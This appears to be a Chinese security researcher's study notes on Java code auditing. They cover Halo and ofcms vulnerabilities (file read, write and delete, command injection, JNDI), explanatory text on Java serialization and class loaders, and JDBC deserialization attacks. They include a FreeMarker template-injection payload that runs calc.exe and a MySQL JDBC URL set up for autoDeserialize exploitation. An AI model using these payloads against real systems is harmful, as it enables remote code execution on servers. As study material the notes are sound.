[Java安全之Filter权限绕过 - nice_0e3 - 博客园](https://www.cnblogs.com/nice0e3/p/14801884.html)



#### Halo博客系统

##### H2 Database 代码注入漏洞

![image-20241227192405513](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227192405513.png?imageMogr2/format/webp)

![image-20241227192413302](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227192413302.png?imageMogr2/format/webp)

![image-20241227192420751](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227192420751.png?imageMogr2/format/webp)

漏洞原理还是和log4j一样，调用了lookup方法可以进行java代码注入



![image-20241227195438489](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227195438489.png?imageMogr2/format/webp)

```c++
javax.naming.InitialContext    
```

![image-20241227195453104](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227195453104.png?imageMogr2/format/webp)

![image-20241227210912306](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227210912306.png?imageMogr2/format/webp)

使用java chain生成即可



![image-20241227210941421](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227210941421.png?imageMogr2/format/webp)



##### 任意文件删除漏洞

![image-20241227200133488](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227200133488.png?imageMogr2/format/webp)

删除文件功能



![image-20241227200140943](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227200140943.png?imageMogr2/format/webp)



![image-20241227200150194](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227200150194.png?imageMogr2/format/webp)

路径拼接，路径穿越即可任意文件删除

##### 任意文件写入

![image-20241227200355517](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227200355517.png?imageMogr2/format/webp)

![image-20241227200400314](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227200400314.png?imageMogr2/format/webp)

![image-20241227200505387](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227200505387.png?imageMogr2/format/webp)

任意文件写入

##### 任意文件读取漏洞

![image-20241227200601893](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227200601893.png?imageMogr2/format/webp)

![image-20241227200626478](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227200626478.png?imageMogr2/format/webp)



##### Freemarker 模板注入

可以编辑模板内容且符合漏洞版本即可触发

```c++
<#assign value="freemarker.template.utility.Execute"?new()>${value("calc.exe")} 
```



![image-20241227205205811](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227205205811.png?imageMogr2/format/webp)

![image-20241227205213456](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227205213456.png?imageMogr2/format/webp)



##### rce

![image-20241227203755752](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227203755752.png?imageMogr2/format/webp)

![image-20241227203800440](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227203800440.png?imageMogr2/format/webp)

![image-20241227204113928](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227204113928.png?imageMogr2/format/webp)

直接命令拼接，注入即可

这里注意要让前一条命令执行失败

![image-20241227204319098](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227204319098.png?imageMogr2/format/webp)

不然会一直卡着加载不执行第二条命令

![image-20241227204511965](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227204511965.png?imageMogr2/format/webp)



搜了一下，似乎这里不存在，最后是以参数分割形式传给process bulider

https://github.com/halo-dev/halo/issues/134



##### 鉴权登录sql分析

```c++
看下鉴权如何进行的
```

拦截器文件

![image-20241227211523622](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227211523622.png?imageMogr2/format/webp)



![image-20241227211532999](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227211532999.png?imageMogr2/format/webp)

session分配鉴权



不会这个数据库的sqli,也比较偏门，不看了



#### ofcms-V1.1.2

前面的cms 大都跟着师傅的思路去做，现在开始自己进行审计

![image-20241228111233805](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241228111233805.png?imageMogr2/format/webp)

和若依相似，采用多模块系统

![image-20241228122314716](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241228122314716.png?imageMogr2/format/webp)

配置数据库文件，导入 ofcms-v1.1.2.sql文件

需要配置下载tomcat服务器启动项目



![image-20241228123252353](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241228123252353.png?imageMogr2/format/webp)

![image-20241228123257401](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241228123257401.png?imageMogr2/format/webp)

部署网上有文章，开始审计

![image-20241228123614096](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241228123614096.png?imageMogr2/format/webp)

这个ico有点熟悉



![image-20241228123635511](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241228123635511.png?imageMogr2/format/webp)

静态生成的html文章页



后台地址

http://127.0.0.1:8081/admin/



先来看看依赖

[apache log4j漏洞复现_log4j 1.2.17漏洞-CSDN博客](https://blog.csdn.net/qq_41874930/article/details/121849303)



![image-20241228124349759](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241228124349759.png?imageMogr2/format/webp)

存在fastjson漏洞

没有发现调用相关漏洞代码的函数位置

admin模块发现shiro

![image-20241228124747004](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241228124747004.png?imageMogr2/format/webp)



但是没有发现默认密钥

shiro

路由配置

![image-20241228125039845](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241228125039845.png?imageMogr2/format/webp)

特定路由鉴权，这里鉴权看看能不能稍后试下绕过

​	

再来看看几套比较大型的吧，研究一下。



先来学手jdbc这里，感觉遇到很多

## java序列化与反序列化



[java反序列化预备全知-先知社区](https://xz.aliyun.com/news/11601)



```(空)
Java 的序列化与反序列化是一种将对象转换为字节流并在需要时重新恢复的机制。下面详细解释其工作原理和文件存储内容：
1. 序列化文件会保存类的结构信息吗？
会。Java 序列化文件（如.ser）包含以下关键信息：

类的元数据：包括类名、包路径、序列化版本 UID（serialVersionUID）、父类信息等。
对象的字段值：非静态（static）和非瞬态（transient）字段的值。
类型信息：每个字段的类型，确保反序列化时能正确恢复对象结构。
2. 完整流程解析
序列化流程
实现Serializable接口：类必须实现java.io.Serializable接口（标记接口，无方法）。
创建ObjectOutputStream：
java
try (ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("data.ser"))) {
    MyClass obj = new MyClass();
    oos.writeObject(obj); // 写入对象
}

写入过程：
检查类的serialVersionUID（若未显式声明，Java 会根据类结构自动生成）。
递归写入对象的所有非static、非transient字段。
若字段引用其他对象，会递归序列化这些对象（确保所有引用对象都实现Serializable）。
反序列化流程
创建ObjectInputStream：
java
try (ObjectInputStream ois = new ObjectInputStream(new FileInputStream("data.ser"))) {
    MyClass obj = (MyClass) ois.readObject(); // 读取对象
}

读取过程：
验证serialVersionUID：若与当前类的 UID 不一致，抛出InvalidClassException。
根据类信息创建对象实例（不调用构造函数）。
按字段顺序恢复值，递归恢复引用对象。
3. 序列化文件存储的具体信息
序列化文件采用二进制格式，包含以下内容：

文件头：
魔术数字（AC ED）：标识 Java 序列化流。
版本号（00 05）：表示序列化协议版本。
类描述：
类名和包路径。
serialVersionUID（8 字节长整型）。
类的修饰符（如final、public）。
字段描述（名称、类型、是否为基本类型）。
对象数据：
每个非static、非transient字段的值。
若字段为引用类型，会包含该对象的类描述和数据（递归结构）。
其他标记：
对已序列化对象的引用（避免循环引用导致的无限递归）。
特殊值（如null、基本类型值）的标记。
4. 关键注意事项
serialVersionUID：建议显式声明，避免类结构变化导致 UID 不一致（如添加字段）。
transient关键字：标记为transient的字段不会被序列化（如密码、临时数据）。
静态字段：static字段属于类，不会被序列化。
继承关系：若父类未实现Serializable，反序列化时会调用父类的无参构造函数。
安全风险：反序列化不受信任的数据可能导致远程代码执行（RCE），需谨慎处理。
示例对比
假设类结构如下：

java
public class User implements Serializable {
    private static final long serialVersionUID = 1L;
    private String name;      // 会被序列化
    private transient int age; // 不会被序列化
    private static String role = "ADMIN"; // 静态字段不会被序列化
}

序列化后，文件会保存name的值和类的元数据，但age和role不会被保存。
总结
Java 序列化文件通过保存类的元数据和对象状态，实现了对象的持久化和跨平台传输。但需注意版本兼容性和安全问题，建议仅用于信任环境或配合加密机制使用。
是不是序列化的文件存储了包名和类名，这样发序列化的适合才会查找包名类名路径信息
是的，你理解得非常正确。Java 序列化文件中确实存储了完整的包名和类名，反序列化时会严格按照这些信息查找并加载对应的类。具体机制如下：
1. 序列化文件中的包名和类名
序列化时，Java 会将对象所属类的完整限定名（包括包路径）写入文件。例如：

类 com.example.User 会被记录为 com.example.User。
反序列化时，JVM 会根据这个名称查找类的字节码（.class 文件）。
2. 反序列化时的类查找流程
当调用 ObjectInputStream.readObject() 时：

读取类名：从序列化文件中提取完整类名（如 com.example.User）。
类加载：
JVM 使用与当前线程关联的类加载器（通常是应用类加载器）查找该类。
查找路径包括：
类路径（classpath）。
模块路径（Java 9+）。
自定义类加载器的搜索路径（如果有）。
验证兼容性：
检查类的 serialVersionUID 是否与序列化时一致。
验证类结构（字段、方法等）是否兼容。
3. 示例说明
假设序列化一个 com.example.User 对象：

java
package com.example;
import java.io.Serializable;

public class User implements Serializable {
    private static final long serialVersionUID = 1L;
    private String name;
    // getters/setters
}

序列化后，文件会包含：

类名：com.example.User。
UID：1L。
字段：name 的值。

反序列化时，若类路径中不存在 com.example.User，会抛出 ClassNotFoundException。
4. 常见问题与注意事项
类路径不一致
问题：如果接收方的类路径中没有该类（如包名变更、类被移动），反序列化失败。
示例：
原类：com.example.User。
接收方类：com.newpackage.User（包名变更）。
结果：ClassNotFoundException。
版本兼容性
问题：若类结构变化（如删除字段），可能导致 InvalidClassException。
解决：显式声明 serialVersionUID，确保版本兼容。
自定义类加载器
若使用自定义类加载器，需确保其能正确加载目标类。
总结
序列化文件中的包名和类名是反序列化的关键依据，JVM 会严格按照这些信息查找类。因此，序列化和反序列化双方必须保持类的完整路径一致，否则会导致类找不到异常。这也是 Java 序列化的局限性之一（依赖相同的类路径和版本）。
java中的类加载器是如何的
Java 中的类加载器（Class Loader）是 JVM 的核心组件之一，负责在运行时动态加载类文件（.class）到内存中。这一机制使得 Java 具有高度的灵活性和扩展性，例如支持插件系统、热部署等特性。
一、类加载器的层次结构
Java 采用双亲委派模型（Parent Delegation Model），类加载器分为以下几层：
1. 启动类加载器（Bootstrap Class Loader）
底层：由 C++ 实现，是 JVM 的一部分。
加载路径：加载 Java 核心库（如rt.jar、java.base模块）。
示例类：java.lang.Object、java.util.ArrayList。
2. 扩展类加载器（Extension Class Loader）
上层：Java 类（sun.misc.Launcher$ExtClassLoader）。
加载路径：加载 JRE 扩展目录（$JAVA_HOME/jre/lib/ext）中的 JAR 包。
3. 应用类加载器（Application Class Loader）
上层：Java 类（sun.misc.Launcher$AppClassLoader）。
加载路径：加载classpath环境变量或-cp参数指定的路径。
默认：程序中默认的类加载器（通过ClassLoader.getSystemClassLoader()获取）。
4. 自定义类加载器（Custom Class Loader）
上层：继承自java.lang.ClassLoader，用户自定义实现。
场景：加载网络、数据库或加密的类文件。
二、双亲委派模型的工作流程
当类加载器需要加载一个类时：

委托父类：先将请求委派给父类加载器处理，直至启动类加载器。
父类尝试加载：
若父类能加载，则返回类。
若父类无法加载（如类不在其加载路径中），则子类尝试加载。
子类加载：若所有父类均无法加载，当前类加载器才尝试从自己的路径加载。
示例流程
加载 com.example.MyClass 时：

应用类加载器 → 扩展类加载器 → 启动类加载器。
启动类加载器检查 rt.jar，未找到。
扩展类加载器检查 lib/ext，未找到。
应用类加载器检查 classpath，找到并加载。
三、为什么使用双亲委派模型？
避免类重复加载：确保类在 JVM 中仅被加载一次。
安全保障：防止恶意代码替换核心类（如java.lang.Object）。
若自定义类加载器尝试加载java.lang包的类，会被启动类加载器拒绝。
四、自定义类加载器的实现
通过继承ClassLoader并重写findClass()方法：

java
public class CustomClassLoader extends ClassLoader {
    private String classPath;

    public CustomClassLoader(String classPath) {
        this.classPath = classPath;
    }

    @Override
    protected Class<?> findClass(String name) throws ClassNotFoundException {
        try {
            // 1. 读取类文件的字节码
            byte[] classData = loadClassData(name);
            // 2. 使用defineClass()将字节码转换为Class对象
            return defineClass(name, classData, 0, classData.length);
        } catch (IOException e) {
            throw new ClassNotFoundException("Class not found: " + name, e);
        }
    }

    private byte[] loadClassData(String name) throws IOException {
        // 从指定路径（如网络、文件系统）加载类字节码
        String path = classPath + "/" + name.replace('.', '/') + ".class";
        try (InputStream is = new FileInputStream(path);
             ByteArrayOutputStream bos = new ByteArrayOutputStream()) {
            byte[] buffer = new byte[1024];
            int bytesRead;
            while ((bytesRead = is.read(buffer)) != -1) {
                bos.write(buffer, 0, bytesRead);
            }
            return bos.toByteArray();
        }
    }
}
使用示例
java
CustomClassLoader loader = new CustomClassLoader("/path/to/classes");
Class<?> clazz = loader.loadClass("com.example.MyClass");
Object obj = clazz.getDeclaredConstructor().newInstance();
五、类加载的关键方法
loadClass(String name)
实现双亲委派逻辑，按层次委托父类加载。
若父类无法加载，调用findClass()。
findClass(String name)
子类需重写此方法，定义如何查找并加载类。
defineClass(byte[] b, int off, int len)
将字节码转换为Class对象，由 JVM 进行验证和初始化。
六、打破双亲委派模型的场景
某些特殊场景需要打破双亲委派规则：

线程上下文类加载器（Thread Context ClassLoader）
场景：SPI（Service Provider Interface）机制（如 JDBC、JNDI）。
原理：父类加载器通过Thread.currentThread().getContextClassLoader()获取子类加载器加载实现类。
热部署（Hot Swap）
场景：动态更新类（如开发工具 JRebel）。
原理：自定义类加载器卸载旧类，加载新类。
OSGi 框架
场景：模块化系统，每个模块有独立的类加载器。
原理：类加载规则由模块间的依赖关系决定。
七、常见问题与面试题
类的唯一性
同一个类由不同类加载器加载，会被视为不同的类。
示例：
java
ClassLoader loader1 = new CustomClassLoader();
ClassLoader loader2 = new CustomClassLoader();
Class<?> clazz1 = loader1.loadClass("com.example.MyClass");
Class<?> clazz2 = loader2.loadClass("com.example.MyClass");
System.out.println(clazz1 == clazz2); // false


类加载过程
加载 → 验证 → 准备 → 解析 → 初始化。
初始化触发条件：实例化、静态方法调用、反射等。
总结
Java 的类加载器通过双亲委派模型实现了类的分层加载和安全隔离，同时提供了灵活的扩展机制（自定义类加载器）。理解类加载器是掌握 Java 高级特性（如热部署、模块化）的基础。

```





[Java反序列化基础篇-01-反序列化概念与利用 - FreeBuf网络安全行业门户](https://www.freebuf.com/articles/web/333697.html)





```(空)
没错，在执行 ois.readObject() 时，Java 序列化机制会自动调用对象里定义的 readObject 方法（如果该方法存在的话）。下面为你详细解释这一过程：
反序列化的调用流程
当你调用 ObjectInputStream.readObject() 时，Java 会先去检查被反序列化的类是否定义了私有的 readObject 方法。
若这个类定义了 readObject 方法，Java 会直接调用该方法，并且把当前的 ObjectInputStream 实例作为参数传递给它。
在自定义的 readObject 方法内部，你可以选择调用 ois.defaultReadObject() 来执行默认的反序列化操作，也可以自行读取各个字段。
示例说明
java
ObjectInputStream ois = new ObjectInputStream(new FileInputStream("data.ser"));
CustomSerializableClass obj = (CustomSerializableClass) ois.readObject();
// 当执行上面这行代码时，Java会自动调用CustomSerializableClass类的readObject方法
关键要点
方法签名必须严格一致：readObject 方法必须被定义为 private void readObject(ObjectInputStream ois)，否则不会被自动调用。
默认反序列化的调用：在自定义的 readObject 方法里，需要显式调用 ois.defaultReadObject() 来恢复对象的非 transient 字段。
自定义读取操作：你可以在 readObject 方法中使用 ois.readInt()、ois.readUTF() 等方法来手动读取字段。
完整调用示例
下面这个例子展示了从调用 readObject() 到执行自定义反序列化逻辑的整个流程：

java
import java.io.*;

public class SerializationExample {
    public static void main(String[] args) {
        try (ObjectInputStream ois = new ObjectInputStream(new FileInputStream("data.ser"))) {
            // 1. 调用ObjectInputStream的readObject()方法
            MyClass obj = (MyClass) ois.readObject();
            // 5. 反序列化完成后，obj对象就可以使用了
            
        } catch (IOException | ClassNotFoundException e) {
            e.printStackTrace();
        }
    }
}

class MyClass implements Serializable {
    private int value;
    private String text;

    // 2. Java序列化机制检测到MyClass定义了readObject方法
    private void readObject(ObjectInputStream ois) throws IOException, ClassNotFoundException {
        // 3. 执行自定义反序列化逻辑
        ois.defaultReadObject(); // 恢复非transient字段
        
        // 可以添加额外的读取逻辑
        this.value = ois.readInt(); // 假设我们额外存储了一个int值
        this.text = ois.readUTF();  // 假设我们额外存储了一个String值
        
        // 4. 方法执行完毕后，控制权返回给ois.readObject()调用处
    }
}




注意事项
方法可见性：readObject 方法必须是 private 的，这样才能确保它只在序列化框架内部被调用。
异常处理：readObject 方法必须声明抛出 IOException 和 ClassNotFoundException 异常。
序列化版本：建议为可序列化的类添加 serialVersionUID，以此保证版本的兼容性。

通过自定义 readObject 方法，你能够灵活地控制对象的反序列化过程，实现数据验证、加密字段的解密等特殊需求。
```



```(空)
ois.readInt() 方法来自 ObjectInputStream 类，它是 Java 标准库中用于反序列化对象的核心类之一。以下是详细说明：
1. ObjectInputStream 类简介
ObjectInputStream 是 Java 输入流的一种，专门用于从字节流中读取对象（反序列化）。它继承自 InputStream，并提供了一系列读取基本数据类型和对象的方法。

关键方法包括：

readObject()：读取一个对象（返回 Object 类型，需强制转换）。
readInt()：读取一个 int 类型的值。
readUTF()：读取一个使用 UTF-8 编码的字符串。
readByte()、readBoolean()、readDouble() 等：读取其他基本数据类型。
2. readInt() 和 readUTF() 的作用
在自定义的 readObject 方法中，你可以使用这些方法手动读取序列化时写入的基本数据类型或对象。例如：

readInt()：读取一个 32 位的整数（对应序列化时的 writeInt(int)）。
readUTF()：读取一个使用 UTF-8 修改版编码的字符串（对应序列化时的 writeUTF(String)）。

示例场景：
如果在序列化时（writeObject 方法）额外写入了数据，就需要在反序列化时（readObject 方法）按相同顺序读取它们。
3. 完整示例
以下代码展示了如何在 readObject 中使用 readInt() 和 readUTF()：

java
import java.io.*;

public class CustomSerializableClass implements Serializable {
    private static final long serialVersionUID = 1L;
    private int value;
    private String text;
    private transient int computedValue; // 临时字段，不直接序列化

    // 序列化时自定义写入逻辑
    private void writeObject(ObjectOutputStream oos) throws IOException {
        oos.defaultWriteObject(); // 写入默认字段
        oos.writeInt(value * 2);  // 额外写入一个加密后的int
        oos.writeUTF("ENCRYPTED_" + text); // 额外写入一个加密后的String
    }

    // 反序列化时自定义读取逻辑
    private void readObject(ObjectInputStream ois) throws IOException, ClassNotFoundException {
        ois.defaultReadObject(); // 读取默认字段
        this.computedValue = ois.readInt() / 2; // 读取并解密int
        this.text = ois.readUTF().replace("ENCRYPTED_", ""); // 读取并解密String
    }

    // Getter方法
    public int getComputedValue() {
        return computedValue;
    }
}
4. 注意事项
读写顺序必须一致：在 writeObject 中写入数据的顺序，必须与 readObject 中读取数据的顺序完全相同。
与 defaultReadObject() 的关系：
defaultReadObject() 会读取未被标记为 transient 的字段。
手动调用 readInt()、readUTF() 等方法是为了读取额外的数据（如 transient 字段或自定义逻辑）。
异常处理：这些方法可能抛出 IOException，需要在 readObject 中处理。
5. 方法来源总结
方法	来源类	作用
ois.readObject()	ObjectInputStream	读取一个对象
ois.readInt()	ObjectInputStream	读取一个 int 值
ois.readUTF()	ObjectInputStream	读取一个 UTF-8 编码的字符串
ois.defaultReadObject()	ObjectInputStream	执行默认的反序列化（恢复非 transient 字段）

这些方法都是 Java 序列化机制的核心组成部分，用于精确控制对象的反序列化过程。

```

### URLDNS

[Java反序列化 — URLDNS利用链分析-先知社区](https://xz.aliyun.com/news/8916)





## jdbc安全

[JDBC Attack漫谈-先知社区](https://xz.aliyun.com/news/15960)

[MySQL JDBC Connector的allowUrlInLocalInfile选项利用-CSDN博客](https://blog.csdn.net/fnmsd/article/details/117436182)



mysql



```
<?xml version="1.0" encoding="UTF-8"?>
<project xmlns="http://maven.apache.org/POM/4.0.0"
         xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
         xsi:schemaLocation="http://maven.apache.org/POM/4.0.0 http://maven.apache.org/xsd/maven-4.0.0.xsd">
    <modelVersion>4.0.0</modelVersion>

    <groupId>space.ink</groupId>
    <artifactId>jdbc</artifactId>
    <version>1.0-SNAPSHOT</version>

    <properties>
        <maven.compiler.source>17</maven.compiler.source>
        <maven.compiler.target>17</maven.compiler.target>
        <project.build.sourceEncoding>UTF-8</project.build.sourceEncoding>
    </properties>
    <dependencies>
        <dependency>
            <groupId>mysql</groupId>
            <artifactId>mysql-connector-java</artifactId>
            <version>8.0.13</version>
        </dependency>
        <dependency>
            <groupId>commons-collections</groupId>
            <artifactId>commons-collections</artifactId>
            <version>3.2.1</version>
        </dependency>
    </dependencies>


</project>
```



```
import java.sql.Connection;
import java.sql.DriverManager;
import com.mysql.jdbc.Driver;
public class Main {
    public static void main(String[] args) throws Exception {
        String ClassName = "com.mysql.jdbc.Driver";
        String JDBC_Url = "jdbc:mysql://127.0.0.1:3306/test?"+
                "autoDeserialize=true"+
                "&queryInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor";
        String username = "root";
        String password = "root";
        Class.forName(ClassName);
        Connection connection = DriverManager.getConnection(JDBC_Url, username, password);
    }
}
```
